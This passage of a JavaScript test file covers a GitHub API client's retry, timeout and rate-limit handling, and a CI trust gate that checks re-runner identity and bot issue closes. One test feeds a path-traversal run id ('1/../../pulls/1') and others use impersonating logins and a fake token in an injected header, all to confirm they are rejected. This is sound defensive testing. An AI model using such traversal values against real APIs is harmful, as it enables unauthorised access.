  const hashed = 'query Q { search(query: "#1", type: ISSUE, first: 1) { issueCount } } mutation M { addStar(input: {}) { clientMutationId } }';
  const gh = flaky([{ status: 500 }, dropped(), dropped(), dropped()]);
  const github = createGitHub({ ...gh.options, random: () => 0 });
  await assert.rejects(github("POST", "/graphql", { query: mutation, variables: { id: "t" } }), (error) => error.status === 500);
  await assert.rejects(github("POST", "/graphql", { query: mutation, variables: { id: "t" } }), TypeError);
  await assert.rejects(github("POST", "/graphql", { query: mixed, operationName: "M" }), TypeError);
  await assert.rejects(github("POST", "/graphql", { query: hashed, operationName: "M" }), TypeError);
  assert.equal(gh.sent.length, 4);
  assert.deepEqual(gh.slept, []);
});

test("createGitHub waits at most 60 s on 5xx answers across all its calls", async () => {
  const gh = flaky(Array.from({ length: 40 }, () => ({ status: 500 })));
  const github = createGitHub({ ...gh.options, random: () => 1, now: () => 0 });
  for (let call = 0; call < 11; call += 1) {
    await assert.rejects(github("GET", PULLS_PATH), (error) => error.status === 500);
  }
  assert.deepEqual(gh.slept.slice(-2), [2000, 4000]);
  assert.equal(gh.slept.reduce((sum, ms) => sum + ms, 0), 60000);
  assert.equal(gh.sent.length, 10 * 3 + 1);
});

const hung = (sent) => async (url, init) => {
  sent.push(url);
  return new Promise((_, reject) => init.signal.addEventListener("abort", () => reject(init.signal.reason)));
};

test("createGitHub aborts a GET that never answers and sends it again", async () => {
  const sent = [];
  const slept = [];
  const github = createGitHub({
    token: "t",
    apiUrl: "https://api.example",
    fetchImpl: hung(sent),
    attemptTimeoutMs: 5,
    sleep: async (ms) => slept.push(ms),
    random: () => 0.5,
    log: () => {},
  });
  await assert.rejects(github("GET", PULLS_PATH), (error) => error.name === "TimeoutError");
  assert.equal(sent.length, 3);
  assert.deepEqual(slept, [1000, 2000]);
});

test("createGitHub never aborts a slow POST and sends it once", async () => {
  const sent = [];
  const github = createGitHub({
    token: "t",
    apiUrl: "https://api.example",
    fetchImpl: async (url, init) => {
      sent.push(init.method);
      await new Promise((resolve) => setTimeout(resolve, 30));
      if (init.signal?.aborted) {
        throw init.signal.reason;
      }
      return new Response(null, { status: 204 });
    },
    attemptTimeoutMs: 5,
    sleep: async () => {},
    log: () => {},
  });
  assert.equal(await github("POST", "/repos/o/r/actions/workflows/pr-unblock-fix-ci.yml/dispatches", {}), null);
  assert.deepEqual(sent, ["POST"]);
});

test("createGitHub aborts a GraphQL query that never answers and sends it again", TIMEOUT_5S, async () => {
  const sent = [];
  const slept = [];
  const github = createGitHub({
    token: "t",
    apiUrl: "https://api.example",
    fetchImpl: hung(sent),
    attemptTimeoutMs: 5,
    sleep: async (ms) => slept.push(ms),
    random: () => 0.5,
    log: () => {},
  });
  await assert.rejects(github("POST", "/graphql", { query: "query { viewer { login } }" }), (error) => error.name === "TimeoutError");
  assert.equal(sent.length, 3);
  assert.deepEqual(slept, [1000, 2000]);
});

test("createGitHub never aborts a slow GraphQL mutation and sends it once", async () => {
  const sent = [];
  const github = createGitHub({
    token: "t",
    apiUrl: "https://api.example",
    fetchImpl: async (url, init) => {
      sent.push(init.method);
      await new Promise((resolve) => setTimeout(resolve, 30));
      if (init.signal?.aborted) {
        throw init.signal.reason;
      }
      return new Response('{"data":{}}', { status: 200 });
    },
    attemptTimeoutMs: 5,
    sleep: async () => {},
    log: () => {},
  });
  assert.deepEqual(await github("POST", "/graphql", { query: "mutation { a }" }), { data: {} });
  assert.deepEqual(sent, ["POST"]);
});

test("createGitHub sends a GraphQL query answered 502 again and a GraphQL mutation answered 502 once", async () => {
  const gh = flaky([{ status: 502 }, { status: 200, body: '{"data":{"n":1}}' }, { status: 502 }, { status: 200 }]);
  const github = createGitHub({ ...gh.options, random: () => 0.5 });
  assert.deepEqual(await github("POST", "/graphql", { query: "query { n }" }), { data: { n: 1 } });
  await assert.rejects(github("POST", "/graphql", { query: "mutation { a }" }), (error) => error instanceof GitHubError && error.status === 502);
  assert.deepEqual(gh.sent, ["POST /graphql", "POST /graphql", "POST /graphql"]);
  assert.deepEqual(gh.slept, [1000]);
});

test("a GraphQL query answered 502 with retry-after is not sent again, and the next call sends nothing", async () => {
  const gh = flaky([{ status: 502, headers: { "retry-after": "60" } }, { status: 200 }, { status: 200 }]);
  const latch = createRateLimitLatch({ now: () => 0, log: () => {}, fail: () => {}, limits: () => ({}), stopFile: null });
  const github = createGitHub({ ...gh.options, random: () => 0, latch });
  await assert.rejects(github("POST", "/graphql", { query: "query { n }" }), RateLimitStop);
  assert.equal(gh.sent.length, 1);
  await assert.rejects(github("GET", PULLS_PATH), RateLimitStop);
  assert.equal(gh.sent.length, 1);
});

function latchClock({ hold = false, start = 0, tick = 0 } = {}) {
  const clock = { now: start };
  const slept = [];
  let failed = 0;
  const latch = createRateLimitLatch({
    now: () => (clock.now += tick),
    log: () => {},
    fail: () => {
      failed += 1;
    },
    limits: () => ({}),
    stopFile: null,
    hold,
  });
  const sleep = async (ms) => {
    slept.push(ms);
    clock.now += ms;
  };
  return { slept, latch, failed: () => failed, options: { latch, sleep, now: () => clock.now } };
}
const secondaryLimit = (seconds) => ({ status: 403, headers: { "retry-after": String(seconds) }, body: '{"message":"You have exceeded a secondary rate limit."}' });

test("createGitHub waits on the rate latch for a reset within the budget, and refuses one past it", async () => {
  const gh = flaky([secondaryLimit(30), { status: 200, body: '[{"number":7}]' }, secondaryLimit(20), { status: 200, body: "[]" }, secondaryLimit(120)]);
  const { slept, failed, options } = latchClock();
  const github = createGitHub({ ...gh.options, ...options, random: () => 0 });
  assert.deepEqual(await github("GET", PULLS_PATH), [{ number: 7 }]);
  assert.deepEqual(slept, [31_000]);
  assert.equal(failed(), 0, "a read that rode the limit out fails nothing");
  await assert.rejects(github("POST", "/graphql", { query: "mutation { a }" }), (error) => error instanceof GitHubError && error.status === 403);
  assert.equal(failed(), 1, "a refused mutation, never resent, fails the step");
  assert.deepEqual(await github("GET", PULLS_PATH), []);
  assert.deepEqual(slept, [31_000, 21_000]);
  assert.deepEqual(gh.sent, [`GET ${PULLS_PATH}`, `GET ${PULLS_PATH}`, "POST /graphql", `GET ${PULLS_PATH}`]);
  await assert.rejects(github("GET", PULLS_PATH), (error) => error instanceof GitHubError && error.status === 403);
  await assert.rejects(github("GET", PULLS_PATH), RateLimitStop);
  assert.equal(gh.sent.length, 5);
  assert.equal(failed(), 3);
});

test("a read answered retry-after 1 at the end of a second waits it out, not refused by the clock moving on", async () => {
  const gh = flaky([secondaryLimit(1), { status: 200, body: '[{"number":7}]' }]);
  const { failed, options } = latchClock({ start: 970, tick: 5 });
  const github = createGitHub({ ...gh.options, ...options, random: () => 0 });
  assert.deepEqual(await github("GET", PULLS_PATH), [{ number: 7 }]);
  assert.equal(failed(), 0);
  assert.equal(gh.sent.length, 2);
});

test("a read answered retry-after 60 mid-second still fits the 60 s budget and is resent", async () => {
  const gh = flaky([secondaryLimit(60), { status: 200, body: '[{"number":7}]' }]);
  const { failed, slept, options } = latchClock({ start: 500 });
  const github = createGitHub({ ...gh.options, ...options, random: () => 0 });
  assert.deepEqual(await github("GET", PULLS_PATH), [{ number: 7 }]);
  assert.equal(failed(), 0);
  assert.deepEqual(slept, [61_500]);
});

test("a read answered retry-after 0 mid-second waits out the 60 s fallback, as on a whole second", async () => {
  const gh = flaky([secondaryLimit(0), { status: 200, body: '[{"number":7}]' }]);
  const { failed, slept, options } = latchClock({ start: 500 });
  const github = createGitHub({ ...gh.options, ...options, random: () => 0 });
  assert.deepEqual(await github("GET", PULLS_PATH), [{ number: 7 }]);
  assert.equal(failed(), 0);
  assert.deepEqual(slept, [60_500]);
});

test("a read that rides out a short rate limit leaves the process green", () => {
  const script = `
    import { createGitHub } from "./.github/scripts/lib/github-client.mjs";
    const answers = [
      new Response('{"message":"You have exceeded a secondary rate limit."}', { status: 403, headers: { "retry-after": "1" } }),
      new Response('[{"number":7}]', { status: 200 }),
    ];
    const github = createGitHub({ token: "t", fetchImpl: async () => answers.shift() });
    console.log("read=" + JSON.stringify(await github("GET", "/repos/o/r/pulls")));
    process.exitCode = 0;
  `;
  const root = path.join(HERE, "../../..");
  const run = spawnSync(process.execPath, ["--input-type=module", "-e", script], { cwd: root, encoding: "utf8", env: { ...process.env, RESOLVED_CONFIG: "", RUNNER_TEMP: "", API_BUDGET_HOLD: "" } });
  assert.match(run.stdout, /read=\[\{"number":7\}\]/);
  assert.doesNotMatch(run.stdout, /::error::/);
  assert.equal(run.status, 0);
});

test("a trust check whose read a holding rate latch refuses stops the lane, never proceeds", async () => {
  const pull = readFileSync(path.join(FIXTURES, "api-pull-42.json"), "utf8");
  const limited = () => new Response('{"message":"API rate limit exceeded for installation ID 1."}', { status: 403, headers: { "x-ratelimit-limit": "5000", "x-ratelimit-remaining": "0", "x-ratelimit-reset": "3600", "x-ratelimit-resource": "core" } });
  const run = (answerPull) => {
    const { options } = latchClock({ hold: true });
    const fetchImpl = async (url) => (url.endsWith("/pulls/42") ? answerPull() : new Response(JSON.stringify(HEAD_REF_AT), { status: 200 }));
    const github = createGitHub({ token: "t", apiUrl: "https://api.example", fetchImpl, log: () => {}, ...options });
    return gate({ eventName: "workflow_dispatch", event: fixture("event-workflow-dispatch.json"), github, prNumber: "42" });
  };
  assert.deepEqual(await run(() => new Response(pull, { status: 200 })), PROCEED);
  const held = await run(limited);
  assert.equal(held.proceed, "false");
  assert.equal(held["head-sha"], "");
});

test("createGitHub counts the time a failed attempt took against the 60 s budget", async () => {
  let clock = 0;
  const sent = [];
  const slept = [];
  const github = createGitHub({
    token: "t",
    apiUrl: "https://api.example",
    fetchImpl: async (url) => {
      sent.push(url);
      clock += 28_000;
      throw new DOMException("The operation was aborted due to timeout", "TimeoutError");
    },
    now: () => clock,
    sleep: async (ms) => {
      slept.push(ms);
      clock += ms;
    },
    random: () => 1,
    log: () => {},
  });
  await assert.rejects(github("GET", PULLS_PATH), (error) => error.name === "TimeoutError");
  assert.equal(sent.length, 2);
  assert.deepEqual(slept, [2000]);
});

const limitedResponse = (seconds) => {
  const { status, headers, body } = secondaryLimit(seconds);
  return new Response(body, { status, headers });
};

test("createGitHub waits out the rate latch before an attempt's timeout starts, so the resent read goes out live", async () => {
  const clock = { now: 0 };
  const latch = createRateLimitLatch({ now: () => clock.now, log: () => {}, fail: () => {}, limits: () => ({}), stopFile: null });
  const sleep = async (ms) => {
    clock.now += ms;
    await new Promise((resolve) => setTimeout(resolve, 80));
  };
  const answers = [limitedResponse(1), new Response('[{"number":7}]', { status: 200 })];
  const aborted = [];
  const fetchImpl = async (_url, init) => {
    aborted.push(init.signal.aborted);
    init.signal.throwIfAborted();
    return answers.shift();
  };
  const github = createGitHub({ token: "t", apiUrl: "https://api.example", fetchImpl, latch, sleep, now: () => clock.now, attemptTimeoutMs: 30, random: () => 0, log: () => {} });
  assert.deepEqual(await github("GET", PULLS_PATH), [{ number: 7 }]);
  assert.deepEqual(aborted, [false, false], "the resent read goes out once, on a live signal");
});

test("createGitHub keeps the rate latch's wait out of the 60 s server-retry budget", async () => {
  const clock = { now: 0 };
  const latch = createRateLimitLatch({ now: () => clock.now, log: () => {}, fail: () => {}, limits: () => ({}), stopFile: null });
  const slept = [];
  const sleep = async (ms) => {
    slept.push(ms);
    clock.now += ms;
  };
  const answers = [() => limitedResponse(55), () => ((clock.now += 5000), new Response("{}", { status: 500 })), () => new Response('[{"number":7}]', { status: 200 })];
  let sent = 0;
  const fetchImpl = async () => answers[sent++]();
  const github = createGitHub({ token: "t", apiUrl: "https://api.example", fetchImpl, latch, sleep, now: () => clock.now, random: () => 0, log: () => {} });
  assert.deepEqual(await github("GET", PULLS_PATH), [{ number: 7 }]);
  assert.equal(sent, 3);
  assert.deepEqual(slept, [56_000, 0]);
});

const FAKE_TOKEN = "fake-secret-marker-9c41";

test("createGitHub raises a non-network fetch error at once and never logs its message", async () => {
  const lines = [];
  let sent = 0;
  const github = createGitHub({
    token: FAKE_TOKEN,
    apiUrl: "https://api.example",
    fetchImpl: async () => {
      sent += 1;
      throw new TypeError(`Headers.append: "Bearer ${FAKE_TOKEN}\n" is an invalid header value.`);
    },
    sleep: async () => {},
    log: (line) => lines.push(line),
  });
  await assert.rejects(github("GET", PULLS_PATH), TypeError);
  assert.equal(sent, 1);
  assert.ok(!lines.join("\n").includes(FAKE_TOKEN));
});

test("a network failure's retry line names the error and its code, not its message", async () => {
  const lines = [];
  const answers = [Object.assign(new TypeError("fetch failed"), { cause: Object.assign(new Error(`connect to ${FAKE_TOKEN}`), { code: "ECONNRESET" }) })];
  const github = createGitHub({
    token: "t",
    apiUrl: "https://api.example",
    fetchImpl: async () => {
      if (answers.length > 0) throw answers.shift();
      return new Response("[]", { status: 200 });
    },
    sleep: async () => {},
    random: () => 0,
    log: (line) => lines.push(line),
  });
  assert.deepEqual(await github("GET", PULLS_PATH), []);
  assert.equal(lines.length, 1);
  assert.match(lines[0], /failed \(TypeError ECONNRESET\)/);
  assert.ok(!lines[0].includes(FAKE_TOKEN));
});

test("commitPulls never logs the REST error's message when it falls back to GraphQL", async () => {
  const lines = [];
  const pulls = await readCommitPulls({
    repository: REPOSITORY,
    sha: HEAD_SHA,
    readRest: async () => {
      throw new TypeError(`Headers.append: "Bearer ${FAKE_TOKEN}\n" is an invalid header value.`);
    },
    readGraphQL: async () => associated(GRAPHQL_PULL_42).data,
    log: (line) => lines.push(line),
  });
  assert.equal(pulls[0].number, 42);
  assert.equal(lines.length, 1);
  assert.ok(!lines[0].includes(FAKE_TOKEN));
});

const GATED_SHA = "9".repeat(40);
const pullAt = (sha) => {
  const pull = fixture("api-pull-42.json");
  pull.head.sha = sha;
  return pull;
};

const lagDispatch = (routes, sleep) =>
  gate({
    eventName: "workflow_dispatch",
    event: fixture("event-workflow-dispatch.json"),
    github: fakeGitHub(routes),
    prNumber: "42",
    sleep,
  });

test("workflow_dispatch: a branch ref read failing other than 404 stops with no-pr and no wait", async () => {
  const sleep = fakeSleep();
  const outputs = await lagDispatch(
    { [pullRoute]: fixture("api-pull-42.json"), [HEAD_REF_ROUTE]: new GitHubError(500, "ref") },
    sleep,
  );
  assert.deepEqual(outputs, STOPPED("no-pr"));
  assert.deepEqual(sleep.waits, []);
});

test("workflow_dispatch: a missing branch ref waits the whole schedule, then stops with head-lag", async () => {
  const sleep = fakeSleep();
  const outputs = await lagDispatch(
    { [pullRoute]: fixture("api-pull-42.json"), [HEAD_REF_ROUTE]: new GitHubError(404, "ref") },
    sleep,
  );
  assert.deepEqual(outputs, STOPPED("head-lag"));
  assert.deepEqual(sleep.waits, [5000, 10_000, 20_000, 25_000]);
});

test("workflow_dispatch: a pulls re-read that fails stops with no-pr", async () => {
  const sleep = fakeSleep();
  const outputs = await lagDispatch(
    { [pullRoute]: inTurn(pullAt(GATED_SHA), new GitHubError(500, "pulls")) },
    sleep,
  );
  assert.deepEqual(outputs, STOPPED("no-pr"));
  assert.deepEqual(sleep.waits, [5000]);
});

test("workflow_dispatch: a pulls read lagging the branch ref is re-read until it shows the branch head", async () => {
  const sleep = fakeSleep();
  const outputs = await lagDispatch({ [pullRoute]: inTurn(pullAt(GATED_SHA), pullAt(GATED_SHA), pullAt(HEAD_SHA)) }, sleep);
  assert.equal(outputs["head-sha"], HEAD_SHA);
  assert.deepEqual(outputs, PROCEED);
  assert.deepEqual(sleep.waits, [5000, 10_000]);
});

test("workflow_dispatch: a pulls read that never reaches the branch ref stops with head-lag", async () => {
  const sleep = fakeSleep();
  assert.deepEqual(await lagDispatch({ [pullRoute]: pullAt(GATED_SHA) }, sleep), STOPPED("head-lag"));
  assert.deepEqual(sleep.waits, [5000, 10_000, 20_000, 25_000]);
});

const prPaths = {
  pull_request: () => ({ eventName: "pull_request", event: fixture("event-pull-request.json") }),
  workflow_dispatch: () => ({
    eventName: "workflow_dispatch",
    event: fixture("event-workflow-dispatch.json"),
    prNumber: "42",
    github: fakeGitHub({ [pullRoute]: fixture("api-pull-42.json") }),
  }),
  workflow_run: () => ({
    eventName: "workflow_run",
    event: fixture("event-workflow-run.json"),
    github: fakeGitHub({ [commitPulls]: [fixture("api-pull-42.json")] }),
  }),
};

for (const [name, path_] of Object.entries(prPaths)) {
  test(`re-runner by id: ${name}, a listed login held by another id stops`, async () => {
    assert.deepEqual(await gate({ ...path_(), rerunner: IMPOSTOR }), STOPPED("untrusted-rerunner"));
  });

  test(`re-runner by id: ${name}, a listed id proceeds whatever its login`, async () => {
    const args = path_();
    args.github ??= fakeGitHub({});
    assert.deepEqual(
      await gate({ ...args, triggeringActor: "kyle-renamed", rerunner: { ...USERS["kyle-sexton"], login: "kyle-renamed" } }),
      PROCEED,
    );
    assert.ok(args.github.calls.includes(OWN_ROUTE));
  });

  test(`re-runner by id: ${name}, a failed own-run read stops`, async () => {
    assert.deepEqual(
      await gate({ ...path_(), ownRun: new GitHubError(403, OWN_ROUTE) }),
      STOPPED("untrusted-rerunner"),
    );
  });
}

const actorPaths = {
  workflow_dispatch: () => ({}),
  push: () => ({ eventName: "push", event: { sender: STRANGER } }),
  issues: () => ({ eventName: "issues", requireKind: "human" }),
};

for (const [name, path_] of Object.entries(actorPaths)) {
  test(`re-runner by id: actor-only ${name}, a listed login held by another id stops`, async () => {
    const { outputs, calls } = await actorOnly({ ...path_(), rerunner: IMPOSTOR });
    assert.deepEqual(outputs, STOPPED("untrusted-rerunner"));
    assert.deepEqual(calls, [OWN_ROUTE]);
  });

  test(`re-runner by id: actor-only ${name}, a failed own-run read stops`, async () => {
    const { outputs } = await actorOnly({ ...path_(), ownRun: new GitHubError(403, OWN_ROUTE) });
    assert.deepEqual(outputs, STOPPED("untrusted-rerunner"));
  });
}

test("re-runner by id: app-label, the App's login held by another id stops", async () => {
  const { outputs } = await appLabel({ rerunner: { ...LANES_APP, id: 9999003 } });
  assert.deepEqual(outputs, STOPPED("untrusted-rerunner"));
});

test("re-runner by id: app-label, a human's login held by another id stops", async () => {
  const { outputs } = await appLabel({ triggeringActor: "kyle-sexton", rerunner: IMPOSTOR });
  assert.deepEqual(outputs, STOPPED("untrusted-rerunner"));
});

test("re-runner by id: app-label, the App as re-runner must still be on the list", async () => {
  const list = writeJson("no-app.json", {
    version: 1,
    actors: [{ id: 153232337, login: "kyle-sexton", kind: "human" }],
  });
  const { outputs } = await appLabel({ list });
  assert.deepEqual(outputs, STOPPED("untrusted-rerunner"));
});

test("re-runner by id: app-label, a failed own-run read stops", async () => {
  const { outputs } = await appLabel({ ownRun: new GitHubError(403, OWN_ROUTE) });
  assert.deepEqual(outputs, STOPPED("untrusted-rerunner"));
});

test("re-runner by id: the admit inputs admit a listed human's or the App's agent-ready label", async () => {
  assert.deepEqual(await appLabel({ sender: KYLE, triggeringActor: "kyle-sexton", deniedActorIds: "" }), {
    outputs: ACTORS_OK,
    calls: [OWN_ROUTE],
  });
  assert.deepEqual(await appLabel({ deniedActorIds: "" }), { outputs: ACTORS_OK, calls: [OWN_ROUTE] });
  const { outputs } = await appLabel({ sender: STRANGER, triggeringActor: "stranger", deniedActorIds: "" });
  assert.deepEqual(outputs, STOPPED("untrusted-actor"));
});

const malformed = {
  "a non-object body": null,
  "an array body": [],
  "no triggering_actor": { id: Number(OWN_RUN_ID), run_attempt: 1 },
  "a string triggering_actor id": {
    id: Number(OWN_RUN_ID),
    run_attempt: 1,
    triggering_actor: { ...USERS["kyle-sexton"], id: "153232337" },
  },
  "another run's id": { id: 39000000002, run_attempt: 1, triggering_actor: USERS["kyle-sexton"] },
  "another attempt": { id: Number(OWN_RUN_ID), run_attempt: 2, triggering_actor: USERS["kyle-sexton"] },
};

for (const [label, ownRun] of Object.entries(malformed)) {
  test(`re-runner by id: a run record with ${label} stops`, async () => {
    assert.deepEqual(
      await gate({ eventName: "pull_request", event: fixture("event-pull-request.json"), ownRun }),
      STOPPED("untrusted-rerunner"),
    );
    const { outputs } = await actorOnly({ ownRun });
    assert.deepEqual(outputs, STOPPED("untrusted-rerunner"));
  });
}

for (const [label, ids] of [
  ["no run id", { runId: "" }],
  ["a malformed run id", { runId: "1/../../pulls/1" }],
  ["no run attempt", { runAttempt: "" }],
]) {
  test(`re-runner by id: ${label} stops before any read`, async () => {
    const github = fakeGitHub({});
    assert.deepEqual(
      await gate({ eventName: "pull_request", event: fixture("event-pull-request.json"), github, ...ids }),
      STOPPED("untrusted-rerunner"),
    );
    assert.deepEqual(github.calls, []);
  });
}

const isLanesApp = (actor) => actor?.id === LANES_APP.id;
const MERGE_SHA = "3333333333333333333333333333333333333333";
const closeComment = (stop, words, user = LANES_APP) => ({
  user,
  created_at: "2026-10-22T00:00:00Z",
  body: [
    "<!-- work-resolve-issue outcome=closed run=555 -->",
    `The work-resolve-issue lane stopped on this issue (\`${stop}\`): the run found the issue's work already on the default branch.`,
    "It closes the issue as completed.",
    "",
    "In the run's words:",
    "",
    `> ${words}`,
  ].join("\n"),
});
const APP_CLOSED = { number: 77, state: "closed", closed_by: LANES_APP };
const BLOCKER = { blocker: true };
const appCloseRoutes = ({ comments = [closeComment("already-done", "already-done: ＃5 shipped it")], message = "fix: tidy (#5)\n\nCloses #77", merged = true, events = [] } = {}) => ({
  "POST /graphql": { data: { repository: { issue: { timelineItems: { nodes: [{ closer: null }] } } } } },
  "GET /repos/o/r/issues/77/comments?per_page=100&page=1": comments,
  "GET /repos/o/r/issues/77": { number: 77, created_at: "2026-10-01T00:00:00Z" },
  "GET /repos/o/r/issues/77/events?per_page=100&page=1": events,
  "GET /repos/o/r": { default_branch: "main" },
  "GET /repos/o/r/pulls/5": { merged_at: merged ? "2026-10-20T00:00:00Z" : null, base: { ref: "main" }, merge_commit_sha: MERGE_SHA },
  [`GET /repos/o/r/commits/${MERGE_SHA}`]: { commit: { message } },
});
const routeClient = (routes, failOn = "") => async (method, path) => {
  const key = `${method} ${path}`;
  if (key === failOn) {
    throw new GitHubError(502, key);
  }
  if (!Object.hasOwn(routes, key)) {
    throw new GitHubError(404, key);
  }
  return routes[key];
};

test("isTrustedClose: the lanes App's already-done close counts when its merged pull request still closes the issue", async () => {
  assert.equal(await isTrustedClose(routeClient(appCloseRoutes()), "o/r", APP_CLOSED, new Set(), isLanesApp), true);
});

test("isTrustedClose: the lanes App's already-done close with its outcome comment counts for nothing once its evidence no longer verifies", async () => {
  const humans = new Set();
  assert.equal(await isTrustedClose(routeClient(appCloseRoutes({ message: "fix: tidy (#5)" })), "o/r", APP_CLOSED, humans, isLanesApp), false, "the merge commit closes nothing");
  assert.equal(await isTrustedClose(routeClient(appCloseRoutes({ merged: false })), "o/r", APP_CLOSED, humans, isLanesApp), false, "the pull request is not merged");
  const reported = [closeComment("already-done", "already-done: ＃5 shipped it"), closeComment("report-delivered", "report-delivered: ＃5 shipped it")];
  assert.equal(await isTrustedClose(routeClient(appCloseRoutes({ comments: reported, message: "fix: tidy (#5)" })), "o/r", APP_CLOSED, humans, isLanesApp), false, "the last close is a report");
  assert.equal(await isTrustedClose(routeClient(appCloseRoutes({ comments: reported, message: "fix: tidy (#5)" })), "o/r", APP_CLOSED, humans, isLanesApp, BLOCKER), true, "the last close is a report, read as a blocker");
});

test("isTrustedClose: the lanes App's verified-done close with its outcome comment counts only while every sub-issue's close holds", async () => {
  const OWNER_ID = 101;
  const humans = new Set([OWNER_ID]);
  const child = (number, extra = {}) => ({ number, state: "closed", state_reason: "completed", closed_by: { id: OWNER_ID }, repository_url: "https://api.github.com/repos/o/r", ...extra });
  const verified = (children) =>
    routeClient({
      ...appCloseRoutes({ comments: [closeComment("verified-done", "verified-done: each done-when item checks out")] }),
      "GET /repos/o/r/issues/77/sub_issues?per_page=100&page=1": children,
      ...Object.fromEntries(children.map((item) => [`GET /repos/o/r/issues/${item.number}`, item])),
    });
  assert.equal(await isTrustedClose(verified([child(80), child(81)]), "o/r", APP_CLOSED, humans, isLanesApp), true);
  assert.equal(await isTrustedClose(verified([child(80), child(81, { state_reason: "not_planned" })]), "o/r", APP_CLOSED, humans, isLanesApp), false, "a not_planned sub-issue");
  assert.equal(await isTrustedClose(verified([child(80), child(81, { closed_by: STRANGER })]), "o/r", APP_CLOSED, humans, isLanesApp), false, "an untrusted close");
  assert.equal(await isTrustedClose(verified([]), "o/r", APP_CLOSED, humans, isLanesApp), false, "no sub-issue");
  assert.equal(await isTrustedClose(verified([child(80), child(81, { repository_url: "https://api.github.com/repos/o/other" })]), "o/r", APP_CLOSED, humans, isLanesApp), false, "a sub-issue in another repository");
});

test("isTrustedClose: a verified-done parent counts for nothing on a sub-issue the lanes App closed report-delivered, even read as a blocker", async () => {
  const report = [closeComment("report-delivered", "report-delivered: the report")];
  const child = { number: 80, state: "closed", state_reason: "completed", closed_by: LANES_APP, repository_url: "https://api.github.com/repos/o/r" };
  const github = routeClient({
    ...appCloseRoutes({ comments: [closeComment("verified-done", "verified-done: each done-when item checks out")] }),
    "GET /repos/o/r/issues/77/sub_issues?per_page=100&page=1": [child],
    "GET /repos/o/r/issues/80": child,
    "GET /repos/o/r/issues/80/comments?per_page=100&page=1": report,
    "GET /repos/o/r/issues/80/events?per_page=100&page=1": [],
  });
  assert.equal(await isTrustedClose(github, "o/r", APP_CLOSED, new Set(), isLanesApp, BLOCKER), false);
  assert.equal(await isTrustedClose(github, "o/r", child, new Set(), isLanesApp, BLOCKER), true, "the same sub-issue read as a blocker");
});

test("isTrustedClose: the lanes App's report-delivered close counts on its outcome comment alone, for a blocker only", async () => {
  const comments = [closeComment("report-delivered", "report-delivered: ＃5 shipped it")];
  assert.equal(await isTrustedClose(routeClient(appCloseRoutes({ comments, message: "fix: tidy (#5)" })), "o/r", APP_CLOSED, new Set(), isLanesApp, BLOCKER), true);
  assert.equal(await isTrustedClose(routeClient(appCloseRoutes({ comments, message: "fix: tidy (#5)" })), "o/r", APP_CLOSED, new Set(), isLanesApp), false, "a sub-issue or parent rule");
});

test("isTrustedClose: a listed human's close counts with no comment read", async () => {
  const humans = new Set([KYLE.id]);
  assert.equal(await isTrustedClose(routeClient({}), "o/r", { ...APP_CLOSED, closed_by: KYLE }, humans, isLanesApp), true);
});

test("isTrustedClose: the lanes App's outcome comment counts for nothing from before the issue's last reopen", async () => {
  const reopened = (at) => [{ event: "reopened", created_at: at }];
  const close = (routes, failOn) => isTrustedClose(routeClient(routes, failOn), "o/r", APP_CLOSED, new Set(), isLanesApp, BLOCKER);
  const report = [closeComment("report-delivered", "the report")];
  assert.equal(await close(appCloseRoutes({ comments: report, events: reopened("2026-10-25T00:00:00Z") })), false);
  assert.equal(await close(appCloseRoutes({ comments: report, events: reopened("2026-10-10T00:00:00Z") })), true);
  assert.equal(await close(appCloseRoutes({ comments: report }), "GET /repos/o/r/issues/77/events?per_page=100&page=1"), false, "an unreadable event list");
  const undated = [{ ...closeComment("report-delivered", "the report"), created_at: undefined }];
  assert.equal(await close(appCloseRoutes({ comments: undated })), false, "a comment with no readable time");
});

test("isTrustedClose: the lanes App's close counts for nothing without its own outcome comment", async () => {
  const humans = new Set();
  const close = (comments) => isTrustedClose(routeClient(appCloseRoutes({ comments })), "o/r", APP_CLOSED, humans, isLanesApp, BLOCKER);
  assert.equal(await close([]), false, "no comment");
  assert.equal(await close([{ user: LANES_APP, created_at: "2026-10-22T00:00:00Z", body: "Closing as a duplicate." }]), false, "an App comment with no outcome marker");
  assert.equal(await close([closeComment("report-delivered", "the report", STRANGER)]), false, "an outcome comment the App did not write");
  assert.equal(await isTrustedClose(routeClient(appCloseRoutes()), "o/r", APP_CLOSED, humans), false, "a caller that names no App");
  assert.equal(await isTrustedClose(routeClient(appCloseRoutes()), "o/r", { ...APP_CLOSED, closed_by: STRANGER }, humans, isLanesApp), false, "an App comment on a close someone else made");
});

test("isTrustedClose: a read that fails leaves the lanes App's close untrusted", async () => {
  for (const failOn of [
    "GET /repos/o/r/issues/77/comments?per_page=100&page=1",
    "GET /repos/o/r/issues/77/events?per_page=100&page=1",
    "GET /repos/o/r/issues/77",
    "GET /repos/o/r",
    "GET /repos/o/r/pulls/5",
    `GET /repos/o/r/commits/${MERGE_SHA}`,
  ]) {
    assert.equal(await isTrustedClose(routeClient(appCloseRoutes(), failOn), "o/r", APP_CLOSED, new Set(), isLanesApp), false, failOn);
  }
});

test("appCloseKind: reads the lanes App's report-delivered close and its comment, and isTrustedClose counts it for a blocker only", async () => {
  const report = { ...closeComment("report-delivered", "the report"), html_url: "https://github.com/o/r/issues/77#issuecomment-1", created_at: "2026-10-28T00:00:00Z" };
  const routes = appCloseRoutes({ comments: [report] });
  assert.deepEqual(await appCloseKind(routeClient(routes), "o/r", 77, isLanesApp), {
    stop: "report-delivered",
    reason: "the report",
    url: "https://github.com/o/r/issues/77#issuecomment-1",
    at: "2026-10-28T00:00:00Z",
  });
  assert.equal(await isTrustedClose(routeClient(routes), "o/r", APP_CLOSED, new Set(), isLanesApp, BLOCKER), true);
  assert.equal(await isTrustedClose(routeClient(routes), "o/r", APP_CLOSED, new Set(), isLanesApp), false);
});

test("appCloseKind: an outsider's close comment or an unreadable comment list reads as no close kind", async () => {
  const forged = appCloseRoutes({ comments: [closeComment("report-delivered", "the report", STRANGER)] });
  assert.equal(await appCloseKind(routeClient(forged), "o/r", 77, isLanesApp), null);
  const routes = appCloseRoutes();
  assert.equal(await appCloseKind(routeClient(routes, "GET /repos/o/r/issues/77/comments?per_page=100&page=1"), "o/r", 77, isLanesApp), null);
});

const FAULTS = [
  ["a 502", () => new GitHubError(502, "read")],
  ["a 503", () => new GitHubError(503, "read")],
  ["a 429", () => new GitHubError(429, "read")],
];

for (const [label, fault] of FAULTS) {
  test(`fault-reason: ${label} on the PR read stops with read-fault, and with the input off with no-pr`, async () => {
    const routes = () => fakeGitHub({ [pullRoute]: fault() });
